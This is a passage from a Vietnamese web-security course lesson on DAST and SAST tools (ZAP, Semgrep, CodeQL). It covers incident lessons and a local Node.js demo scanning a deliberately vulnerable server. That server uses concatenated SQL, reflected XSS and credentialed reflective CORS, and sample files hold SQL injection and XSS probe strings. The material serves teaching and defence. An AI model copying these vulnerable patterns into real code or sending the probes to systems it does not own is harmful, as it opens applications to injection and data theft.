<li><strong>MOVEit Transfer (2023 — <code>CVE-2023-34362</code>, Progress Software):</strong> Một lỗ hổng SQL injection dạng <strong>zero-day</strong> trong phần mềm truyền tệp quản lý của bên thứ ba bị khai thác hàng loạt trước khi có bản vá, ảnh hưởng tới <strong>hàng nghìn tổ chức</strong> (khoảng 2.700 tổ chức theo nhiều báo cáo sự cố). <em>Bài học công cụ quét:</em> Với lỗ hổng zero-day trong sản phẩm đóng của bên thứ ba, bộ SAST/DAST của chính bạn không thể đọc mã nguồn nhà cung cấp hay báo trước lỗi chưa công bố — vì vậy phòng thủ đúng là thu hẹp bề mặt tấn công (không phơi cổng quản trị/truyền tệp ra Internet khi không cần), theo dõi cảnh báo hãng và vá cực nhanh. Ngược lại, nơi SAST theo dõi vết bẩn (như CodeQL) và DAST thực sự toả sáng để chặn SQLi là trên <strong>mã nguồn do chính đội bạn viết</strong> (ví dụ các hàm tìm kiếm như <code>handleSearch</code> trong Demo 2 bên dưới), giúp bắt đường injection trước khi PR lên production.</li>
<li><strong>Equifax (2017 — <code>CVE-2017-5638</code>, Apache Struts):</strong> Theo báo cáo điều tra của Quốc hội Mỹ và Văn phòng Trách nhiệm Chính phủ Hoa Kỳ (U.S. GAO), công cụ quét lỗ hổng nội bộ đã được chạy <em>sau khi</em> có bản vá Apache Struts — nhưng lại bỏ sót cổng giải quyết khiếu nại bị dính lỗi vì máy quét trỏ nhầm thư mục/phạm vi. <em>Bài học công cụ quét:</em> Máy quét chỉ bảo vệ được những đường dẫn mà nó thật sự chạm tới. Dịch vụ phụ bị quên, subdomain staging bỏ lọt, hay ZAP chạy không đăng nhập rồi dừng ở trang login đều tạo cảm giác an toàn giả.</li>
<li><strong>Log4Shell (2021 — <code>CVE-2021-44228</code>, Apache Log4j2):</strong> Header HTTP không đáng tin (như <code>User-Agent</code>) chảy thẳng vào lời gọi <code>logger</code>, kích hoạt tra cứu JNDI từ xa và thực thi mã tuỳ ý (RCE). <em>Bài học công cụ quét:</em> Không có chiếc đũa thần duy nhất — SCA (quét thư viện phụ thuộc ở <a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Bài 8.1</a>) phát hiện phiên bản gói lỗi, SAST lần luồng header bẩn vào sink nguy hiểm, còn DAST gửi mẫu kiểm an toàn tới endpoint đang chạy thật.</li>
</ul>

<h3>3. Chạy ZAP trên ứng dụng thử: Quét thụ động (Passive) và Quét chủ động (Active)</h3>
<p>Trước khi gửi bất kỳ request thăm dò tự động nào, hãy nhớ quy tắc đạo đức bắt buộc:</p>
<div class="callout warn"><strong>Quy tắc đạo đức &amp; an toàn cho mọi demo quét:</strong> Mọi demo DAST trong bài này chỉ chạy trên server tạm bật ở <code>127.0.0.1</code> (địa chỉ nội bộ trên chính máy bạn) và đóng sạch ngay trong <code>finally</code>. Khi chạy ZAP thật bằng Docker, chỉ trỏ tới ứng dụng lab cục bộ (như OWASP Juice Shop ở <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Bài 0.1</a> hoặc container staging của chính bạn) — tuyệt đối không quét production hay trang web của người khác khi chưa có văn bản cho phép.</div>

<p>ZAP có hai chế độ quét hoàn toàn khác nhau mà lập trình viên bắt buộc phải phân biệt:</p>
<ol>
<li><strong>Quét thụ động (Passive Scan — chỉ quan sát, không tấn công):</strong> ZAP gửi request bình thường (hoặc làm proxy nghe lén khi bạn duyệt web / chạy test tự động) rồi soi phản hồi HTTP mà <em>không</em> chèn chuỗi tấn công. Nó phát hiện thiếu CSP, thiếu <code>X-Content-Type-Options: nosniff</code>, cookie thiếu <code>HttpOnly</code> / <code>SameSite</code>, lộ header <code>X-Powered-By</code> và lỗi CORS phản chiếu Origin lạ. Vì không làm biến đổi dữ liệu, <code>zap-baseline.py</code> an toàn để chạy trong CI trên môi trường staging.</li>
<li><strong>Quét chủ động (Active Scan — chủ động bắn mẫu thử tấn công):</strong> ZAP cố tình chèn payload kiểm thử SQL injection, XSS phản xạ, đi ngược thư mục (path traversal), tiêm lệnh vào tham số URL, header, body JSON và form, rồi soi xem server có văng lỗi CSDL, phản chiếu thẻ HTML thô hay trả dư bản ghi không. Chế độ này (<code>zap-full-scan.py</code>) <strong>chỉ</strong> chạy trên máy cục bộ hoặc môi trường staging biệt lập có dữ liệu giả.</li>
</ol>

<p>Trên máy cá nhân đã cài Docker (<a href="/courses/docker">khoá Docker</a>), đây là lệnh chạy ảnh Docker chính thức của ZAP vào ứng dụng thử chạy ở cổng 3000 <em>(đoạn này không chạy trong bài vì môi trường chạy chỉ có Node; lưu ý <code>zap-baseline.py</code> mặc định chỉ xuất <code>-r</code> HTML, <code>-J</code> JSON, <code>-x</code> XML và <code>-w</code> Markdown, không xuất SARIF trực tiếp)</em>:</p>
<pre><code class="language-bash"><span class="tok-comment"># 1. Bật một ứng dụng thử thật (OWASP Juice Shop ở Bài 0.1) chỉ trên 127.0.0.1</span>
docker run --rm -d --name juice-shop -p 127.0.0.1:3000:3000 bkimminich/juice-shop

<span class="tok-comment"># 2. Chạy ZAP Thụ động thật (an toàn cho máy cục bộ / staging CI; khoảng 1-2 phút)</span>
<span class="tok-comment"># Trên Docker Desktop (macOS/Windows), host.docker.internal trỏ về localhost máy thật.</span>
<span class="tok-comment"># Trên Linux, đổi host.docker.internal thành 127.0.0.1 và thêm --network host.</span>
docker run --rm -t -v "&#36;(pwd)/zap-reports:/zap/wrk/:rw" &#92;
  ghcr.io/zaproxy/zaproxy:stable zap-baseline.py &#92;
  -t http://host.docker.internal:3000 &#92;
  -r zap-baseline.html -J zap-baseline.json
echo "ZAP exit code: &#36;?"

<span class="tok-comment"># 3. Quét chủ động đầy đủ (CHỈ chạy trên app lab / staging có dữ liệu giả!)</span>
docker run --rm -t -v "&#36;(pwd)/zap-reports:/zap/wrk/:rw" &#92;
  ghcr.io/zaproxy/zaproxy:stable zap-full-scan.py &#92;
  -t http://host.docker.internal:3000 &#92;
  -r zap-full.html</code></pre>

<div class="callout warn"><strong>Mini-DAST bên dưới chỉ mô phỏng — hãy chạy <code>zap-baseline.py</code> thật vào Juice Shop và đọc <code>exit code</code>!</strong> Demo 1 dưới đây là một script Node.js thu nhỏ để minh hoạ cơ chế Quét thụ động và Quét chủ động; nó <em>không phải</em> ZAP thật. Trên máy bạn có cài Docker, hãy chạy lệnh <code>zap-baseline.py</code> thật ở trên vào OWASP Juice Shop rồi xem <code>echo &#36;?</code> — hiểu đúng mã thoát của <code>zap-baseline.py</code> là chìa khoá để dựng cổng CI:
<ul>
<li><code>0</code> = <strong>Sạch (PASS)</strong> — không có cảnh báo <code>FAIL</code> lẫn <code>WARN</code> nào.</li>
<li><code>1</code> = <strong>FAIL</strong> — có ít nhất một cảnh báo được đặt mức <code>FAIL</code> trong tệp cấu hình luật (<code>-c zap.conf</code>). CI sẽ báo đỏ.</li>
<li><code>2</code> = <strong>WARN</strong> — có ít nhất một <code>WARN</code> và không có <code>FAIL</code>. Mặc định <code>zap-baseline.py</code> xếp mọi cảnh báo vào <code>WARN</code>, nên khi quét Juice Shop thường trả về <code>2</code>! Trong CI, thêm cờ <code>-I</code> nếu muốn <code>WARN</code> không làm gãy build, đồng thời dùng tệp <code>-c zap.conf</code> để nâng các luật nghiêm trọng lên <code>FAIL</code> cho cổng CI chặn thật.</li>
<li><code>3</code> = <strong>Lỗi khác / không chạy được</strong> — quá trình quét gặp lỗi thực thi (ví dụ sai tham số dòng lệnh, không kết nối được tới URL mục tiêu, hoặc lỗi ngoại lệ khi chạy).</li>
</ul>
</div>

<p>Để <em>nhìn tận mắt</em> từng dòng cơ chế Quét thụ động + Quét chủ động mà không phải tải ảnh container hàng trăm MB, hãy chạy Demo 1 dưới đây. Script tự bật hai server HTTP + SQLite thật trên <code>127.0.0.1:18561</code> (cố ý có lỗ) và <code>127.0.0.1:18562</code> (đã vá), rồi cho bộ mô phỏng mini-DAST 2 pha quét lần lượt cả hai.</p>
<p><em>Giải thích nhanh cú pháp Node.js:</em> <code>DatabaseSync</code> thuộc mô-đun có sẵn <code>node:sqlite</code> (dùng không cần cờ từ Node 22.13 / 23.4; từ 22.5–22.12 cần thêm <code>--experimental-sqlite</code>), còn <code>encodeURIComponent(probe)</code> mã hoá các ký tự đặc biệt như dấu nháy, khoảng trắng, <code>&lt;</code> / <code>&gt;</code> trước khi ghép vào chuỗi truy vấn URL.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-2-cong-cu/01-mini-dast-zap-style.mjs</span>
<span class="tok-comment">// Bộ quét DAST thu nhỏ kiểu ZAP (Quét thụ động + Quét chủ động), chỉ chạy cục bộ</span>
<span class="tok-comment">// trên 127.0.0.1:18561 (cố ý có lỗ) và 127.0.0.1:18562 (đã vá).</span>
import http from 'node:http';
import { DatabaseSync } from 'node:sqlite';

function createBooksDb() {
  const db = new DatabaseSync(':memory:');
  db.exec(&#96;
    CREATE TABLE books (id INTEGER PRIMARY KEY, title TEXT, is_public INTEGER);
    INSERT INTO books (id, title, is_public) VALUES
      (1, 'Web Security Basics', 1),
      (2, 'Node.js in Practice', 1),
      (3, 'INTERNAL_ADMIN_DRAFT_SECRET', 0);
  &#96;);
  return db;
}

function escapeHtml(value) {
  return String(value)
    .replace(/&amp;/g, '&amp;amp;')
    .replace(/&lt;/g, '&amp;lt;')
    .replace(/&gt;/g, '&amp;gt;')
    .replace(/"/g, '&amp;quot;')
    .replace(/'/g, '&amp;#39;');
}

function buildServer(hardened) {
  const db = createBooksDb();
  const ALLOWED_ORIGIN = 'https://app.labflow.local';

  const server = http.createServer((req, res) =&gt; {
    const url = new URL(req.url, 'http://127.0.0.1');
    const origin = req.headers.origin;

    if (hardened) {
      res.setHeader('Content-Security-Policy', "default-src 'self'; frame-ancestors 'none'");
      res.setHeader('X-Content-Type-Options', 'nosniff');
      res.setHeader('X-Frame-Options', 'DENY');
      if (origin === ALLOWED_ORIGIN) {
        res.setHeader('Access-Control-Allow-Origin', ALLOWED_ORIGIN);
        res.setHeader('Access-Control-Allow-Credentials', 'true');
        res.setHeader('Vary', 'Origin');
      }
    } else {
      res.setHeader('X-Powered-By', 'Express 4.18.2');
      if (origin) {
        res.setHeader('Access-Control-Allow-Origin', origin);
        res.setHeader('Access-Control-Allow-Credentials', 'true');
      }
    }

    if (url.pathname === '/') {
      const cookie = hardened
        ? 'sid=demo-session-token; Path=/; HttpOnly; SameSite=Lax'
        : 'sid=demo-session-token; Path=/';
      res.setHeader('Set-Cookie', cookie);
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
      res.end('&lt;h1&gt;LabFlow Book Portal&lt;/h1&gt;&lt;p&gt;Endpoint: /search?q=node&lt;/p&gt;');
      return;
    }

    if (url.pathname === '/search') {
      const q = url.searchParams.get('q') ?? '';
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
      const rendered = hardened ? escapeHtml(q) : q;
      res.end(&#96;&lt;html&gt;&lt;body&gt;&lt;p&gt;Results for: &#36;{rendered}&lt;/p&gt;&lt;/body&gt;&lt;/html&gt;&#96;);
      return;
    }

    if (url.pathname === '/api/books') {
      const title = url.searchParams.get('title') ?? '';
      try {
        let rows;
        if (hardened) {
          const stmt = db.prepare(
            'SELECT id, title FROM books WHERE is_public = 1 AND title LIKE ?'
          );
          rows = stmt.all(&#96;%&#36;{title}%&#96;);
        } else {
          <span class="tok-comment">// Cố ý nối chuỗi SQL có lỗ hổng (chỉ dùng cho demo cục bộ)</span>
          const sql = &#96;SELECT id, title FROM books WHERE is_public = 1 AND title LIKE '%&#36;{title}%'&#96;;
          rows = db.prepare(sql).all();
        }
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ count: rows.length, items: rows }));
      } catch (err) {
        res.writeHead(500, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ error: hardened ? 'Internal error' : err.message }));
      }
      return;
    }

    res.writeHead(404, { 'Content-Type': 'text/plain' });
    res.end('Not Found');
  });

  return { server, db };
}

async function runMiniZapScan(baseUrl, label) {
  const alerts = [];
  const addAlert = (phase, risk, confidence, cwe, title, url, evidence) =&gt; {
    alerts.push({ phase, risk, confidence, cwe, title, url, evidence });
  };

  <span class="tok-comment">// --- PHA 1: QUÉT THỤ ĐỘNG (chỉ quan sát phản hồi thường, không tiêm payload) ---</span>
  const homeRes = await fetch(&#96;&#36;{baseUrl}/&#96;, {
    headers: { Origin: 'https://evil.example' },
  });
  const headers = homeRes.headers;

  if (!headers.get('content-security-policy')) {
    addAlert('PASSIVE', 'Medium', 'High', 'CWE-693', 'Content Security Policy (CSP) Header Not Set', &#96;&#36;{baseUrl}/&#96;, '(header absent)');
  }
  if ((headers.get('x-content-type-options') || '').toLowerCase() !== 'nosniff') {
    addAlert('PASSIVE', 'Low', 'Medium', 'CWE-693', 'X-Content-Type-Options Header Missing', &#96;&#36;{baseUrl}/&#96;, '(header absent)');
  }
  if (headers.get('x-powered-by')) {
    addAlert('PASSIVE', 'Low', 'Medium', 'CWE-200', 'Server Leaks Information via X-Powered-By', &#96;&#36;{baseUrl}/&#96;, &#96;X-Powered-By: &#36;{headers.get('x-powered-by')}&#96;);
  }
  const setCookie = headers.get('set-cookie') || '';
  if (setCookie &amp;&amp; !/httponly/i.test(setCookie)) {
    addAlert('PASSIVE', 'Medium', 'High', 'CWE-1004', 'Cookie Without HttpOnly Flag', &#96;&#36;{baseUrl}/&#96;, setCookie);
  }
  if (
    headers.get('access-control-allow-origin') === 'https://evil.example' &amp;&amp;
    headers.get('access-control-allow-credentials') === 'true'
  ) {
    addAlert('PASSIVE', 'High', 'High', 'CWE-942', 'Permissive CORS Reflects Arbitrary Origin with Credentials', &#96;&#36;{baseUrl}/&#96;, 'ACAO: https://evil.example + ACAC: true');
  }

  <span class="tok-comment">// --- PHA 2: QUÉT CHỦ ĐỘNG (gửi mẫu thăm dò có kiểm soát chỉ tới 127.0.0.1) ---</span>
  const xssProbe = '"&gt;&lt;zapprobe123&gt;';
  const xssUrl = &#96;&#36;{baseUrl}/search?q=&#36;{encodeURIComponent(xssProbe)}&#96;;
  const xssBody = await (await fetch(xssUrl)).text();
  if (xssBody.includes(xssProbe)) {
    addAlert('ACTIVE', 'High', 'High', 'CWE-79', 'Cross Site Scripting (Reflected)', xssUrl, xssProbe);
  }

  const normalBooks = await (await fetch(&#96;&#36;{baseUrl}/api/books?title=Node&#96;)).json();
  const sqliProbe = "' OR 1=1 --";
  const sqliUrl = &#96;&#36;{baseUrl}/api/books?title=&#36;{encodeURIComponent(sqliProbe)}&#96;;
  const sqliRes = await fetch(sqliUrl);
  const sqliBody = await sqliRes.json();
  const leakedPrivate = Array.isArray(sqliBody.items) &amp;&amp; sqliBody.items.some((b) =&gt; /INTERNAL_ADMIN/.test(b.title));
  if (sqliRes.status === 500 || leakedPrivate || (sqliBody.count &gt; normalBooks.count &amp;&amp; sqliBody.count &gt;= 3)) {
    addAlert(
      'ACTIVE',
      'High',
      'High',
      'CWE-89',
      'SQL Injection (Query Parameter title)',
      sqliUrl,
      &#96;normal_count=&#36;{normalBooks.count}, injected_count=&#36;{sqliBody.count}, leaked_private=&#36;{leakedPrivate}&#96;
    );
  }

  console.log(&#96;&#92;n=== Mini-DAST Report: &#36;{label} (&#36;{baseUrl}) ===&#96;);
  if (alerts.length === 0) {
    console.log('Alerts: 0 (PASS - no passive or active issues detected)');
    return;
  }
  const counts = { High: 0, Medium: 0, Low: 0 };
  for (const a of alerts) {
    counts[a.risk]++;
    console.log(&#96;[&#36;{a.phase}][&#36;{a.risk}][&#36;{a.cwe}] &#36;{a.title}&#96;);
    console.log(&#96;  URL: &#36;{a.url}&#96;);
    console.log(&#96;  Evidence: &#36;{a.evidence}&#96;);
  }
  console.log(&#96;Summary: &#36;{alerts.length} alerts (High: &#36;{counts.High}, Medium: &#36;{counts.Medium}, Low: &#36;{counts.Low})&#96;);
}

async function main() {
  const vuln = buildServer(false);
  const safe = buildServer(true);

  await new Promise((resolve) =&gt; vuln.server.listen(18561, '127.0.0.1', resolve));
  await new Promise((resolve) =&gt; safe.server.listen(18562, '127.0.0.1', resolve));

  try {
    await runMiniZapScan('http://127.0.0.1:18561', 'Vulnerable Local App');
    await runMiniZapScan('http://127.0.0.1:18562', 'Hardened Local App');
  } finally {
    await new Promise((resolve) =&gt; vuln.server.close(resolve));
    await new Promise((resolve) =&gt; safe.server.close(resolve));
    vuln.db.close();
    safe.db.close();
  }
}

main();</code></pre>

<p>Chạy <code>node chay/sec-10-2-cong-cu/01-mini-dast-zap-style.mjs</code>:</p>
<div class="out">=== Mini-DAST Report: Vulnerable Local App (http://127.0.0.1:18561) ===
[PASSIVE][Medium][CWE-693] Content Security Policy (CSP) Header Not Set
  URL: http://127.0.0.1:18561/
  Evidence: (header absent)
[PASSIVE][Low][CWE-693] X-Content-Type-Options Header Missing
  URL: http://127.0.0.1:18561/
  Evidence: (header absent)
[PASSIVE][Low][CWE-200] Server Leaks Information via X-Powered-By
  URL: http://127.0.0.1:18561/
  Evidence: X-Powered-By: Express 4.18.2
[PASSIVE][Medium][CWE-1004] Cookie Without HttpOnly Flag
  URL: http://127.0.0.1:18561/
  Evidence: sid=demo-session-token; Path=/
[PASSIVE][High][CWE-942] Permissive CORS Reflects Arbitrary Origin with Credentials
  URL: http://127.0.0.1:18561/
  Evidence: ACAO: https://evil.example + ACAC: true
[ACTIVE][High][CWE-79] Cross Site Scripting (Reflected)
  URL: http://127.0.0.1:18561/search?q=%22%3E%3Czapprobe123%3E
  Evidence: "&gt;&lt;zapprobe123&gt;
[ACTIVE][High][CWE-89] SQL Injection (Query Parameter title)
  URL: http://127.0.0.1:18561/api/books?title='%20OR%201%3D1%20--
  Evidence: normal_count=1, injected_count=3, leaked_private=true
Summary: 7 alerts (High: 3, Medium: 2, Low: 2)

=== Mini-DAST Report: Hardened Local App (http://127.0.0.1:18562) ===
Alerts: 0 (PASS - no passive or active issues detected)</div>

<p>Hãy đọc kỹ từng dòng cảnh báo — đó chính là cấu trúc của một báo cáo ZAP thật: <strong>Pha quét</strong> (Passive hay Active), <strong>Mức rủi ro (Risk)</strong> (High/Medium/Low), <strong>Mã CWE</strong> (Common Weakness Enumeration — danh mục điểm yếu chuẩn, ví dụ <code>CWE-79</code> là XSS, <code>CWE-89</code> là SQLi), <strong>URL</strong>, và <strong>Bằng chứng (Evidence)</strong> (chuỗi phản chiếu hoặc bất thường chứng minh lỗi thật). Ngay khi chuyển sang truy vấn SQLite tham số hoá, escape HTML, danh sách trắng CORS, cookie <code>HttpOnly</code> và đủ header nền, toàn bộ 7 cảnh báo giảm về 0.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — chạy Quét chủ động (Active Scan) của ZAP lên production hoặc hệ thống không thuộc quyền sở hữu.</strong> Người mới hay trỏ <code>zap-full-scan.py</code> thẳng vào VPS đang chạy thật hoặc cổng trường "để thử xem có an toàn không". Active Scan sẽ gửi biểu mẫu hàng loạt, thử cả các endpoint sửa/xoá, làm đầy log, ghi hỏng dữ liệu CSDL thật, còn việc quét hệ thống không phải của mình vi phạm pháp luật và quy định trường/công ty. Chỉ chạy Active Scan trong Docker cục bộ hoặc staging dùng dữ liệu giả; trên production chỉ dùng phép kiểm chỉ-đọc thuộc quyền bạn hoặc trong khung giờ kiểm thử được phê duyệt.</p></div>

<h3>4. Chạy Semgrep và CodeQL: từ mẫu cấu trúc AST đến theo dõi luồng dữ liệu bẩn (Taint Tracking)</h3>
<p>DAST chỉ chạy được khi ứng dụng đã dựng xong. Để bắt lỗi <em>ngay vài giây sau khi viết code</em> ngay trong Pull Request, các đội kết hợp <strong>Semgrep</strong> và <strong>CodeQL</strong>.</p>

<p><strong>Semgrep</strong> phân tích tệp JavaScript/TypeScript/Java thành AST, cho phép chạy cả bộ luật cộng đồng (<code>p/owasp-top-ten</code>, <code>p/javascript</code>, <code>p/typescript</code>) lẫn luật YAML riêng dài khoảng 15 dòng của đội bạn. Dưới đây là lệnh Semgrep CLI thật cùng một luật tuỳ biến chặn chính lỗi upload URL ký sẵn đã gặp trong sự cố dự án sinh viên thật <em>(đoạn này không chạy trong bài; cùng hành vi với luật tuỳ biến trong Demo 2 ở dưới)</em>:</p>
<pre><code class="language-bash"><span class="tok-comment"># Chạy bộ luật OWASP + JS/TS cộng đồng cùng luật riêng của đội,</span>
<span class="tok-comment"># xuất SARIF gốc và trả exit code 1 khi có phát hiện chặn build (--error)</span>
semgrep scan &#92;
  --config p/owasp-top-ten &#92;
  --config p/javascript &#92;
  --config .semgrep/custom-rules.yml &#92;
  --error &#92;
  --sarif -o semgrep.sarif
echo "Semgrep exit code: &#36;?"</code></pre>
<p><em>Mẹo dựng cổng CI:</em> Mặc định <code>semgrep scan</code> in ra phát hiện rồi vẫn trả mã thoát <code>0</code> (CI vẫn xanh!). Muốn dùng Semgrep làm cổng chặn CI, bắt buộc thêm cờ <strong><code>--error</code></strong> để lệnh trả về mã thoát <code>1</code> khi có cảnh báo chặn. Bạn có thể thử chạy thật <code>semgrep scan --config p/javascript --error ./src</code> trên một thư mục thử cục bộ để thấy output và mã thoát thật.</p>

<pre><code class="language-text"><span class="tok-comment"># .semgrep/custom-rules.yml — luật chốt riêng của đội (minh hoạ YAML)</span>
rules:
  - id: org.upload.presign-must-sanitize-content-type
    languages: [javascript, typescript]
    severity: ERROR
    message: "PutObjectCommand ContentType must pass through safePresignContentType()."
    patterns:
      - pattern: new PutObjectCommand({ ..., ContentType: &#36;CT, ... })
      - pattern-not: new PutObjectCommand({ ..., ContentType: safePresignContentType(...), ... })
    metadata:
      cwe: "CWE-434: Unrestricted Upload of File with Dangerous Type"</code></pre>
<p><em>Giải thích nhanh cú pháp Semgrep:</em> Trong YAML của Semgrep, <code>&#36;CT</code> là <strong>biến mẫu (metavariable)</strong> khớp mọi biến hoặc biểu thức, dấu <code>...</code> bỏ qua các thuộc tính khác trong object, còn <code>pattern-not</code> loại trừ trường hợp đã bọc hàm an toàn để không báo nhầm. Lưu ý thêm rằng bản Semgrep OSS mã nguồn mở cũng đã có chế độ <code>mode: taint</code> trong phạm vi một tệp (và bản Pro mở rộng taint xuyên nhiều tệp).</p>

<p><strong>CodeQL</strong> đi sâu hơn nữa vào phân tích ngữ nghĩa và luồng dữ liệu trên toàn kho mã. Trong GitHub Actions (<a href="/courses/github-actions">khoá GitHub Actions</a>), bạn bật CodeQL chỉ bằng một tệp workflow — và GitHub tự động hiển thị kết quả SARIF cùng sơ đồ đường đi dữ liệu từng bước ngay trong tab <strong>Security &rarr; Code scanning</strong> <em>(đoạn minh hoạ GitHub Actions YAML — không chạy trong bài)</em>:</p>
<pre><code class="language-text"><span class="tok-comment"># .github/workflows/codeql.yml (minh hoạ workflow)</span>
name: "CodeQL Security Scan"
on:
  push:
    branches: [ main ]
  pull_request:
    branches: [ main ]
  schedule:
    - cron: '0 2 * * 1'   <span class="tok-comment"># Quét định kỳ mỗi tuần để hưởng các truy vấn CodeQL mới</span>

jobs:
  analyze:
    runs-on: ubuntu-latest
    permissions:
      security-events: write
      contents: read
    steps:
      - uses: actions/checkout@v5
      - uses: github/codeql-action/init@v4
        with:
          languages: javascript-typescript
          queries: security-extended
      - uses: github/codeql-action/analyze@v4</code></pre>
<p><em>Lưu ý phiên bản:</em> CodeQL Action <code>@v3</code> đến hạn ngừng hỗ trợ (deprecate) vào tháng 12/2026, vì vậy các workflow mới nên dùng <code>@v4</code> (và <code>actions/checkout@v5</code> hoặc mới hơn). Trước khi chép bất kỳ GitHub Action nào vào dự án thật, hãy kiểm tra trang Releases chính thức của action đó để lấy phiên bản mới nhất — và cân nhắc ghim theo commit SHA đầy đủ trong CI production.</p>

<div class="callout warn"><strong>Cảnh báo mô phỏng — chỉ mô phỏng cơ chế, KHÔNG phải output của Semgrep hay CodeQL thật:</strong> Demo 2 dưới đây dùng các quy tắc regex/chuỗi tự viết bằng JavaScript thuần để minh hoạ sự khác nhau về cơ chế giữa (1) regex ngây thơ, (2) <strong>khớp mẫu cấu trúc thuần (<code>pattern:</code>)</strong> — <em>không phải</em> chế độ <code>mode: taint</code> của Semgrep, và (3) <strong>theo dõi luồng vết bẩn (taint flow)</strong> (<code>Source &rarr; Step &rarr; Barrier &rarr; Sink</code>). Số <code>TP/FP/FN/TN</code> trên 5 tệp mẫu nhỏ này <strong>chỉ mang tính minh hoạ</strong>, không phải bài đo hiệu năng giữa Semgrep thật và CodeQL thật. Cụ thể, vì <code>case3-taint-flow.js</code> nằm gọn trong một tệp, Semgrep OSS thật khi viết luật <code>mode: taint</code> <em>vẫn bắt được</em> Ca 3 (và nếu khai báo <code>pattern-sanitizers</code> cho <code>parseInt</code>, cũng sẽ không báo nhầm Dương tính giả ở Ca 4); lợi thế rõ nhất của CodeQL hiện ra khi luồng dữ liệu đi xuyên nhiều tệp và chuỗi gọi phức tạp.</div>

<p>Vì sao công ty kết hợp luật khớp mẫu AST với máy theo dõi luồng dữ liệu thay vì chỉ dùng regex? Hãy chạy Demo 2 để xem tận mắt ba cấp độ phân tích tĩnh được mô phỏng — <strong>Regex đơn giản</strong>, <strong>Khớp mẫu thuần (mô phỏng luật <code>pattern:</code> của Semgrep, không phải <code>mode: taint</code>)</strong> và <strong>Theo dõi vết bẩn (mô phỏng CodeQL / Semgrep <code>mode: taint</code>)</strong> — chạy trên năm tệp mẫu nhỏ (SQLi trực tiếp, comment + hằng chuỗi an toàn, SQLi đi qua nhiều hàm trong cùng một tệp, dữ liệu đã qua rào chắn <code>Number.parseInt</code>, và luật upload riêng của đội).</p>
<p><em>Giải thích nhanh cú pháp JavaScript:</em> <code>new Map()</code> lưu từng biến đang mang vết bẩn (tainted) kèm mảng các bước nó đi qua, còn hàm <code>stripComments(code)</code> gỡ chú thích <code>//</code> và <code>/* ... */</code> giống cách bộ phân tích AST tự bỏ qua comment.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-2-cong-cu/02-ast-pattern-vs-taint-scanner.mjs</span>
<span class="tok-comment">// Mô phỏng cơ chế học thuật (KHÔNG phải output Semgrep hay CodeQL thật!) so sánh 3 cấp độ</span>
<span class="tok-comment">// quét tĩnh trên 5 tệp mẫu nhỏ:</span>
<span class="tok-comment">// (1) Regex đơn giản, (2) Khớp mẫu thuần (như Semgrep &#96;pattern:&#96;, KHÔNG phải &#96;mode: taint&#96;),</span>
<span class="tok-comment">// (3) Theo dõi luồng vết bẩn (như CodeQL, hoặc Semgrep OSS &#96;mode: taint&#96; kèm &#96;pattern-sanitizers&#96;).</span>
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

const SAMPLES = {
  <span class="tok-comment">// Ca 1: SQLi trực tiếp (Dương tính thật với cả 3 bộ mô phỏng)</span>
  'case1-direct-sqli.js': &#96;
export function searchBooks(req, db) {
  const q = req.query.q;
  return db.query(&#92;&#96;SELECT * FROM books WHERE title LIKE '%&#92;&#36;{q}%'&#92;&#96;);
}
&#96;,
  <span class="tok-comment">// Ca 2: Comment + hằng chuỗi cứng (An toàn; Regex ngây thơ sẽ báo Dương tính giả)</span>
  'case2-comment-and-const.js': &#96;
// Legacy note: never write db.query(&#92;&#96;SELECT * FROM users WHERE id = &#92;&#36;{req.query.id}&#92;&#96;)
export function listPublicBooks(db) {
  const tableName = 'books';
  return db.query(&#92;&#96;SELECT id, title FROM &#92;&#36;{tableName} WHERE is_public = 1&#92;&#96;);
}
&#96;,
  <span class="tok-comment">// Ca 3: Luồng bẩn nhiều bước trong cùng 1 tệp</span>
  <span class="tok-comment">// (Regex &amp; luật khớp mẫu thuần bỏ sót -&gt; FN; bộ taint như CodeQL hoặc Semgrep &#96;mode: taint&#96; bắt được)</span>
  'case3-taint-flow.js': &#96;
function normalizeSearch(raw) {
  return raw.trim().toLowerCase();
}
function runRawSearch(db, term) {
  const sql = "SELECT id, title FROM books WHERE title LIKE '%" + term + "%'";
  return db.query(sql);
}
export function handleSearch(req, db) {
  const userInput = req.query.keyword;
  const cleaned = normalizeSearch(userInput);
  return runRawSearch(db, cleaned);
}
&#96;,
  <span class="tok-comment">// Ca 4: Dữ liệu đã qua rào chắn Number.parseInt</span>
  <span class="tok-comment">// (Bộ taint có khai báo sanitizer/barrier xoá vết bẩn -&gt; TN; luật khớp mẫu thuần báo nhầm FP)</span>
  'case4-sanitized-barrier.js': &#96;
export function getBookById(req, db) {
  const rawId = req.query.id;
  const safeId = Number.parseInt(rawId, 10);
  if (!Number.isInteger(safeId)) throw new Error('Invalid id');
  return db.query(&#92;&#96;SELECT id, title FROM books WHERE id = &#92;&#36;{safeId}&#92;&#96;);
}
&#96;,
  <span class="tok-comment">// Ca 5: Luật nội bộ của đội (Luật Semgrep tuỳ biến bắt thiếu safePresignContentType)</span>
  'case5-custom-upload-policy.js': &#96;
export function presignSafe(req, s3) {
  const safeCt = safePresignContentType(req.body.contentType);
  return s3.putObject({ Bucket: 'media', Key: 'u1/a.bin', ContentType: safeCt });
}
export function presignMissingGuard(req, s3) {
  const rawCt = req.body.contentType;
  return s3.putObject({ Bucket: 'media', Key: 'u1/b.html', ContentType: rawCt });
}
&#96;,
};

const GROUND_TRUTH = {
  'case1-direct-sqli.js': { vuln: true, kind: 'SQLi (direct)' },
  'case2-comment-and-const.js': { vuln: false, kind: 'Safe (comment + const)' },
  'case3-taint-flow.js': { vuln: true, kind: 'SQLi (multi-hop taint)' },
  'case4-sanitized-barrier.js': { vuln: false, kind: 'Safe (parseInt barrier)' },
  'case5-custom-upload-policy.js': { vuln: true, kind: 'Custom policy (upload ContentType)' },
};

function stripComments(code) {
  return code.replace(/&#92;/&#92;/.*&#36;/gm, '').replace(/&#92;/&#92;*[&#92;s&#92;S]*?&#92;*&#92;//g, '');
}

